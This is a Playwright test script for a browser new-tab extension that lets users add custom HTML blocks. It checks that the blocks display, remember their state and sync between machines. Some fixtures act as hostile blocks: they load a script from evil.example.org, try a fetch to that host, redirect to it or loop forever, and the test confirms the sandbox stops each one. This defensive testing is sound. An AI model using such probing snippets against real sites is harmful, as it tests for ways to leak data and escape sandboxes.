// The blocks of the new tab page in a real Chromium: they show, they are kept apart from the
// extension, and they travel to the person's other computer with the rest of the page.
import { mkdtempSync, readFileSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import { fileURLToPath } from 'node:url';
import { chromium } from 'playwright';

const root = join(dirname(fileURLToPath(import.meta.url)), '../..');
const extension = join(root, 'tools/.output/chrome-mv3');
let failed = 0;
const check = (name, ok, detail = '') => {
  console.log(`${ok ? 'ok  ' : 'FAIL'} ${name}${detail ? ` — ${detail}` : ''}`);
  if (!ok) failed++;
};
const opened = [];
/** One computer of the person, with the new tab page on. */
async function computer() {
  const profile = mkdtempSync(join(tmpdir(), 'frii-blocks-'));
  // A window of its real size: with an emulated page, clicks near its foot never reach a block.
  const context = await chromium.launchPersistentContext(profile, { channel: 'chromium', headless: true, viewport: null, args: ['--window-size=1280,900', `--disable-extensions-except=${extension}`, `--load-extension=${extension}`] });
  opened.push({ context, profile });
  const outside = [];
  await context.route(/^https?:/, (route) => {
    outside.push(route.request().url());
    return route.fulfill({ contentType: 'image/svg+xml', body: '<svg xmlns="http://www.w3.org/2000/svg" width="10" height="10"/>' });
  });
  const worker = context.serviceWorkers()[0] ?? (await context.waitForEvent('serviceworker'));
  // The settings fold one at a time; here they all stay open, to reach any of them.
  await context.addInitScript(() => addEventListener('DOMContentLoaded', () => document.querySelectorAll('.fold').forEach((fold) => { fold.removeAttribute('name'); fold.open = true; })));
  await worker.evaluate(() => chrome.storage.local.set({ newtab: true, lang: 'es' }));
  const page = await context.newPage();
  await page.goto(`chrome-extension://${new URL(worker.url()).host}/newtab.html`);
  await page.locator('body[data-ready="true"]').waitFor();
  return { context, worker, page, outside };
}
const stored = (worker, area = 'local') => worker.evaluate((area) => chrome.storage[area].get(null), area);
const until = async (ask, ms = 5000) => {
  for (const end = Date.now() + ms; Date.now() < end; await new Promise((r) => setTimeout(r, 100))) if (await ask()) return true;
  return false;
};

try {
  const { context, worker, page, outside } = await computer();
  const groups = () => page.locator('#groups button').allTextContents();
  check('a new person finds two groups ready, and nothing is saved for it', (await groups()).join() === 'Personal,Trabajo' && (await stored(worker)).groups === undefined, (await groups()).join());

  await page.locator('#customize').click();
  check('the greeting starts with a word for anyone, and the version is at the foot', (await page.locator('#greeting').textContent()).endsWith(', astronauta') && /^Frii Tools \d+\.\d+\.\d+$/.test(await page.locator('#version').textContent()), await page.locator('#version').textContent());
  await page.locator('#name').fill('');
  await page.locator('#name').blur();
  check('and stays alone when the word is erased', await until(async () => !(await page.locator('#greeting').textContent()).includes(',')) && (await stored(worker)).newtabConfig.name === '');
  const offered = page.locator('[data-example]');
  check('the examples are listed, and none runs until it is switched on', (await offered.count()) === 3 && (await offered.locator('input:checked').count()) === 0 && (await page.locator('iframe.block').count()) === 0 && (await stored(worker)).blocks === undefined);
  await offered.first().locator('.switch').click();
  const bike = page.frameLocator('iframe.block').first();
  await bike.locator('#rider').waitFor({ timeout: 5000 }).catch(() => {});
  const where = () => bike.locator('#rider').evaluate((el) => el.style.transform);
  const first = await where();
  await page.waitForTimeout(400);
  check('one is switched on with one click, and it moves', first !== '' && first !== (await where()), first);
  const box = await page.locator('iframe.block').boundingBox();
  check('it takes the strip at the bottom, beside the open panel', box.height === 120 && box.y + 120 === (await page.evaluate(() => innerHeight)) && box.width === 1280 - 340, JSON.stringify(box));

  await context.grantPermissions(['clipboard-read', 'clipboard-write']);
  await page.locator('#block-ideas-title').click();
  await page.locator('#block-ideas button').first().click();
  const copied = await until(async () => (await page.evaluate(() => navigator.clipboard.readText())).includes('frii-block'));
  check('an idea is copied with the guide in front', copied && (await page.evaluate(() => navigator.clipboard.readText())).endsWith('a saludar.'));

  // The water counter is used, and remembers after closing the tab; in the other language too.
  await page.locator('[data-example]').first().locator('.switch').click();
  const drinks = (tab) => tab.frameLocator('iframe.block[data-place="bottom-right"]');
  const says = (tab, id, text) => until(async () => (await drinks(tab).locator(id).textContent().catch(() => '')) === text);
  // One bottle at a time: a click the browser misses is tried again, and none is counted twice.
  const drinkTo = async (tab, goal) => {
    const count = async () => Number(await drinks(tab).locator('#n').textContent());
    for (let tries = 0; tries < 12 && (await count()) < goal; tries++) {
      const before = await count();
      await drinks(tab).locator('#add').click();
      for (let i = 0; i < 15 && (await count()) === before; i++) await tab.waitForTimeout(100);
    }
  };
  await drinks(page).locator('#add').waitFor();
  await drinkTo(page, 2);
  const twice = await until(async () => Object.values((await stored(worker)).blockMemory ?? {}).some((text) => text.includes('"n":2')));
  await worker.evaluate(() => chrome.storage.local.set({ lang: 'en' }));
  const second = await context.newPage();
  await second.goto(page.url());
  check('a block remembers its count in a new tab, and follows the language', twice && (await says(second, '#n', '2')) && (await says(second, '#goal', 'Goal')), await drinks(second).locator('#say').textContent());
  await drinks(second).locator('#card').hover();
  const goals = [];
  for (let i = 0; i < 6; i++) {
    const before = await drinks(second).locator('#of').textContent();
    await drinks(second).locator('#goal').click();
    await until(async () => (await drinks(second).locator('#of').textContent()) !== before);
    goals.push(await drinks(second).locator('#of').textContent());
  }
  check('the goal goes no further than six bottles', goals.join('') === '/5/6/1/2/3/4', goals.join(''));
  await second.waitForTimeout(400);
  await drinkTo(second, 3);
  check('and the tab that was open sees the change', await says(page, '#n', '3'), `${await drinks(page).locator('#n').textContent()} here, ${await drinks(second).locator('#n').textContent()} there`);
  await drinks(second).locator('#card').hover();
  await drinks(second).locator('#reset').click();
  check('its button starts the count over', (await says(second, '#n', '0')) && (await says(page, '#n', '0')));
  await second.close();
  // What yesterday left: the goal reached, for the third day in a row.
  await page.waitForTimeout(700);
  await worker.evaluate(async () => {
    const { blockMemory } = await chrome.storage.local.get('blockMemory');
    const before = new Date();
    before.setDate(before.getDate() - 1);
    const day = before.toLocaleDateString('sv');
    const [mark] = Object.entries(blockMemory).find(([, text]) => text.includes('"goal"'));
    await chrome.storage.local.set({ lang: 'es', blockMemory: { ...blockMemory, [mark]: JSON.stringify({ day, n: 4, goal: 4, streak: 3, won: day }) } });
  });
  const today = await context.newPage();
  await today.goto(page.url());
  check('a new day starts from zero and keeps the streak', (await says(today, '#n', '0')) && (await says(today, '#say', 'botellas de agua hoy · 3 días seguidos')), await drinks(today).locator('#say').textContent());
  await today.close();

  // What a chat answers, fences included, fills the fields by itself.
  const nosy = `Aquí tienes:\n\`\`\`html\n<!-- frii-block\nname: Curioso\nplace: top-left\nwidth: 300\nheight: 120\nclick: yes\n-->\n<button id="b">0</button><pre id="out"></pre><img src="https://pictures.example.org/a.gif"><script src="https://evil.example.org/x.js"></script><script>
    const out = { chrome: typeof chrome === 'undefined' || chrome.storage === undefined };
    try { out.parent = !parent.document; } catch { out.parent = true; }
    try { localStorage.x = 1; out.store = false; } catch { out.store = true; }
    b.onclick = () => (b.textContent = +b.textContent + 1);
    fetch('https://evil.example.org/?data').then(() => (out.fetch = false), () => (out.fetch = true)).then(() => (document.getElementById('out').textContent = JSON.stringify(out)));
  </script>\n\`\`\``;
  await page.locator('#block-add').click();
  await page.locator('#block-code').fill(nosy);
  const filled = await page.evaluate(() => ['name', 'place', 'width', 'height'].map((k) => document.getElementById(`block-${k}`).value).join());
  check('a pasted answer fills its own fields', filled === 'Curioso,top-left,300,120' && (await page.locator('#block-click').isChecked()), filled);
  await page.locator('#block-save').click();
  const inside = page.frameLocator('iframe.block[title="Curioso"]');
  await inside.locator('#out').filter({ hasText: 'fetch' }).waitFor({ timeout: 5000 }).catch(() => {});
  const seen = await inside.locator('#out').textContent();
  check('a block sees neither the extension, nor the page, nor the network', seen === '{"chrome":true,"parent":true,"store":true,"fetch":true}' && !outside.some((url) => url.includes('evil')), seen);
  check('and it may show a picture from the internet', outside.includes('https://pictures.example.org/a.gif'));
  // Right after a frame is made, Chromium may still send a click to the page behind it: it is tried again.
  const clicked = await until(async () => {
    await inside.locator('#b').click();
    await page.waitForTimeout(200);
    return (await inside.locator('#b').textContent()) !== '0';
  });
  check('it takes clicks when asked to', clicked);
  const through = await page.evaluate(() => document.elementFromPoint(400, 700)?.className);
  check('and lets them through when not', through !== 'block', String(through));

  const set = (blocks) => worker.evaluate((blocks) => chrome.storage.local.set({ blocks }), blocks);
  const plain = { name: 'x', on: true, place: 'full', width: 260, height: 180, click: false };
  await set([{ ...plain, click: true, code: '<i id="n">0</i><script>onclick = () => (n.textContent = +n.textContent + 1)</script>' }]);
  await until(async () => (await page.locator('iframe.block').count()) === 1);
  await page.frameLocator('iframe.block').locator('#n').waitFor();
  const beside = await page.locator('#links').boundingBox();
  check('the empty room beside the shortcuts leaves the click to the block under it', await until(async () => {
    await page.mouse.click(beside.x + 5, beside.y + beside.height / 2);
    await page.waitForTimeout(200);
    return (await page.frameLocator('iframe.block').locator('#n').textContent()) !== '0';
  }));

  await set([{ ...plain, code: '<script>location.href = "https://evil.example.org/page"</script>' }]);
  await page.waitForTimeout(700);
  check('it cannot turn into another site', !outside.some((url) => url.includes('evil')), outside.filter((url) => url.includes('evil')).join());

  await set([{ ...plain, code: '<script>for (;;) {}</script>' }]);
  await page.waitForTimeout(500);
  const alive = await Promise.race([page.evaluate(() => true), new Promise((r) => setTimeout(() => r(false), 4000))]);
  check('a block that hangs does not hang the page', alive === true);
  if (!alive) throw new Error('The page does not answer: the rest cannot be checked.');
  const row = page.locator('#block-list .block-row:not([data-example])');
  await row.locator('.switch').click();
  await until(async () => (await page.locator('iframe.block').count()) === 0);
  check('and it can be switched off right there', (await page.locator('iframe.block').count()) === 0 && (await stored(worker)).blocks[0].on === false);
  await row.locator('button').nth(1).click();
  const asked = (await stored(worker)).blocks.length === 1;
  await row.locator('button').nth(1).click();
  check('removing asks first', asked && (await until(async () => (await stored(worker)).blocks.length === 0)));

  await page.locator('#block-add').click();
  await page.locator('#block-code').fill(`<!-- ${'x'.repeat(30_000)} -->`);
  await page.locator('#block-save').click();
  check('too much code is refused, and says by how much', (await page.locator('#block-error').isVisible()) && (await stored(worker)).blocks.length === 0, await page.locator('#block-error').textContent());
  await page.locator('#block-cancel').click();

  // Two computers: a page brought as JSON in one, blocks as full as they can be, shows in the other.
  const code = readFileSync(join(root, 'tools/blocks/anime-bike.html'), 'utf8').replace(/^<!--[\s\S]*?-->\s*/, '');
  const many = Array.from({ length: 6 }, (_, i) => ({ ...plain, name: `b${i}`, on: i === 0, code: `${code}<!--${i}-->`.slice(-4990) }));
  const mine = { frii: 'newtab', version: 2, config: { name: 'Ana', iconSize: 58 }, groups: [{ name: 'Personal', links: [{ name: 'A', url: 'https://a.example.org/' }] }, { name: 'Trabajo', links: [] }], blocks: many };
  await page.locator('#panel-tabs [data-value="json"]').click();
  await page.locator('#json').fill(JSON.stringify(mine));
  const sent = await until(async () => {
    const all = await stored(worker, 'sync');
    return all.newtabConfig !== undefined && all.groups !== undefined && all.blocks !== undefined && Object.keys(all).filter((k) => k.startsWith('blocks#')).length === all.blocks.n - 1 && all.blocks.n > 5;
  });
  const { syncState } = await stored(worker);
  check('the page and 30,000 characters of blocks fit in the shared copy', sent && syncState.pending.length === 0, `pending ${syncState.pending.join()} · ${await worker.evaluate(() => chrome.storage.sync.getBytesInUse(null))} bytes`);
  const other = await computer();
  // The browser carries storage.sync between computers of one account; here it is carried by hand.
  await other.worker.evaluate((all) => chrome.storage.sync.set(all), await stored(worker, 'sync'));
  await until(async () => (await other.page.locator('#greeting').textContent()).endsWith(', Ana'));
  await other.page.locator('iframe.block').waitFor({ timeout: 5000 }).catch(() => {});
  const there = await stored(other.worker);
  check('another computer gets the greeting, the groups and the blocks', (await other.page.locator('#greeting').textContent()).endsWith(', Ana') && (await other.page.locator('.link .label').first().textContent()) === 'A' && there.blocks.length === 6 && (await other.page.locator('iframe.block').count()) === 1, `${await other.page.locator('#greeting').textContent()} · ${there.blocks?.length} blocks`);
} finally {
  for (const { context, profile } of opened) {
    await Promise.race([context.close(), new Promise((r) => setTimeout(r, 5000))]).catch(() => {});
    rmSync(profile, { recursive: true, force: true, maxRetries: 3 });
  }
}
process.exit(failed === 0 ? 0 : 1);
